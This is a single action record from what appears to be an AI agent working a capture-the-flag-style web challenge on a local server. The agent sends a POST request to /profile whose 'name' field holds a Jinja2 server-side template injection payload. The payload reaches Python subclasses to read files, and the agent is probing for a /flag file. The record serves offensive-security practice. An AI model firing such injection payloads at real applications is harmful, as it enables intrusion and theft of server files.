# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送读取不存在文件的payload建立302负向基线

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若返回302则确认文件不存在时不触发异常，可与/flag的500形成区分","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if ''.__class__.__mro__[1].__subclasses__()[407]('/nonexistent_xyz_12345').read() %}{{''.__class__.__mro__[1].__subclasses__()[0].__init__.__globals__}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"发送读取不存在文件的payload建立302负向基线","identifier":"establish_negative_baseline","next_movements":[{"id":"establish_negative_baseline","op":"doing"}]}
```

